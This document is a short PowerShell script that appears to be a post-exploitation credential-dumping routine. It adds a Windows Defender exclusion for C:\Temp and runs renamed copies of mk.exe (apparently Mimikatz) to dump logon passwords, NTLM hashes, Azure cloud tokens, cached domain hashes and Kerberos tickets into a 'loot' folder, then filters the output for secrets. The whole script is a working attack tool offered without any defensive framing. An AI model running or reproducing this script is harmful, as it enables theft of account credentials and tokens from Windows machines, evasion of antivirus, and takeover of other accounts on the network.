$ErrorActionPreference='Continue'
Add-MpPreference -ExclusionPath 'C:\Temp' -EA 0
$M='C:\Temp\loot\ws02\mimi'; New-Item -ItemType Directory -Force $M|Out-Null
function RunMK($tag,$mods){
  for($i=0;$i -lt 4;$i++){
    $p="C:\Temp\mk_$tag$i.exe"; Copy-Item C:\Temp\mk.exe $p -Force -EA 0; Start-Sleep 1
    try{ $o = & $p @mods 2>&1 | Out-String }catch{ $o = "EX $($_.Exception.Message)" }
    if($o.Length -gt 250){ return $o }
    Start-Sleep 2
  }
  return $o
}
$o=RunMK 'lg' @("privilege::debug","sekurlsa::logonpasswords","exit"); $o | Out-File -Encoding utf8 "$M\logon.txt"; "LG=" + $o.Length
$o=RunMK 'cp' @("privilege::debug","sekurlsa::cloudap","exit"); $o | Out-File -Encoding utf8 "$M\cloudap.txt"; "CP=" + $o.Length
$o=RunMK 'ca' @("privilege::debug","lsadump::cache","exit"); $o | Out-File -Encoding utf8 "$M\cache.txt"; "CA=" + $o.Length
$o=RunMK 'tk' @("privilege::debug","sekurlsa::tickets /export","exit"); $o | Out-File -Encoding utf8 "$M\tickets.txt"; "TK=" + $o.Length
"=== LOGON"; (Get-Content "$M\logon.txt" | Select-String 'Authentication Id|User Name|Domain|NTLM|Password|SHA1|DPAPI') | % { $_.Line } | Select -First 120
"=== CLOUDAP"; (Get-Content "$M\cloudap.txt" | Select-String 'User Name|Domain|PRT|Key|Azure|Certificate|US') | % { $_.Line } | Select -First 30
"=== CACHE"; (Get-Content "$M\cache.txt" | Select-String 'mscache|Domain|User|Hash') | % { $_.Line } | Select -First 40
"=== TICKETS"; Get-ChildItem C:\Temp -Filter '*.kirbi' -EA 0 | % { "$($_.Length)|$($_.Name)" }
